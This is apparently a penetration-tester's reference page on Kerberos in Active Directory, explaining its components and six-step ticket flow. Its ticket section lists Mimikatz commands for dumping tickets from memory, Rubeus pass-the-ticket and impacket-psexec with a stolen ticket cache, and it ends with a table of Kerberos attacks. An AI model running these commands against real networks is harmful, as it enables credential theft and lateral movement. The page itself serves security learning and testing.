# Kerberos Authentication (Port 88)

Kerberos is the default authentication protocol in Windows Active Directory.

## Core Components

| Component | Role |
| :--- | :--- |
| **KDC (Key Distribution Center)** | Runs on Domain Controllers; consists of **AS** and **TGS**. |
| **AS (Authentication Service)** | Validates initial credentials (`AS-REQ`) and issues a **TGT** (`AS-REP`). |
| **TGS (Ticket Granting Service)** | Validates the TGT (`TGS-REQ`) and issues a **Service Ticket** (`TGS-REP`). |
| **TGT (Ticket Granting Ticket)** | Encrypted with the `krbtgt` account's key (AES256/RC4); contains Session Key, username, expiration, and **PAC**. |
| **SPN (Service Principal Name)** | Identifies a service instance (`service_class/host:port/service_name`, e.g., `HTTP/web.<DOMAIN>`). |
| **PAC (Privilege Attribute Certificate)** | Authorization data (User SID, group memberships, privileges), signed by the KDC. |

## Authentication Flow (6 Steps)

```text
Client                    KDC (DC)                    Service Server
  |                          |                              |
  |--1. AS-REQ-------------->|                              |
  |  (User + Enc Timestamp)  |                              |
  |<-2. AS-REP---------------|                              |
  |  (TGT + Session Key)     |                              |
  |--3. TGS-REQ------------->|                              |
  |  (TGT + SPN)             |                              |
  |<-4. TGS-REP--------------|                              |
  |  (Service Ticket)        |                              |
  |--5. AP-REQ--------------------------------------------->|
  |  (Service Ticket)                                       |
  |<-6. AP-REP----------------------------------------------|
     (Access Granted)
```

1. **AS-REQ**: Client sends username + timestamp encrypted with a key derived from the user's password (pre-authentication).
2. **AS-REP**: KDC returns TGT (encrypted with the `krbtgt` key) + Session Key (encrypted with the user's key).
3. **TGS-REQ**: Client sends TGT + target SPN + authenticator (encrypted with TGT session key).
4. **TGS-REP**: KDC returns Service Ticket (encrypted with the service account's key — AES/RC4, or NTLM hash when RC4 is used) + Service Session Key.
5. **AP-REQ**: Client presents Service Ticket to the target service.
6. **AP-REP**: Service decrypts the ticket with its own key, validates the PAC, and grants access.

## Ticket Formats & Conversion

- **`.kirbi`** (Windows / Mimikatz / Rubeus)
- **`.ccache`** (Linux / Impacket)

```cmd
Invoke-Mimikatz -Command '"sekurlsa::tickets /export"'
klist
.\Rubeus.exe ptt /ticket:<base64_kirbi>
```

```bash
# Linux
export KRB5CCNAME=/path/to/ticket.ccache
impacket-psexec -k -no-pass '<DOMAIN>/<USERNAME>@<TARGET_HOST>'

# Convert .kirbi <-> .ccache
impacket-ticketConverter ticket.kirbi ticket.ccache
impacket-ticketConverter ticket.ccache ticket.kirbi
```

## Related Kerberos Attacks

| Attack | Description | Page |
|---|---|---|
| **AS-REP Roasting** | Request AS-REP for users without Kerberos pre-authentication | [AS-REP Roasting](asreproasting.md) |
| **Kerberoasting** | Request TGS-REP for accounts with SPNs and crack offline | [Kerberoasting](kerberoasting.md) |
| **Delegation Attacks** | Abuse Unconstrained, Constrained, or RBCD ticket forwarding | [Delegation Attacks](delegation.md) |
| **Pass-the-Ticket / PtH** | Reuse exported `.kirbi`/`.ccache` tickets or NTLM hashes | [Pass-the-Hash](../lateral/pass-the-hash.md) |
